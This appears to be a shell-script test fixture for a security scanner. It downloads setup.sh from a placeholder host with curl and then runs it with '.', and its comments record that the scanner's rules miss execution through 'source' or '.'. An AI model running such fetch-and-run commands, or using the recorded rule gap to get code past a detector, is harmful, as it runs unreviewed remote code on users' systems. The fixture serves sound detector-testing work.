#!/bin/sh
# Download an installer script, then execute it in the current shell
# with `.` — the G59 swap shape TP2. The G59 section 4 branch would
# fire code.split_download_and_execute_candidate here; the shipped
# rules do not cover `source`/`.` execution, so this is a documented
# mismatch (the G59 residual).
set -eu
curl -o setup.sh https://example.invalid/setup.sh
. ./setup.sh
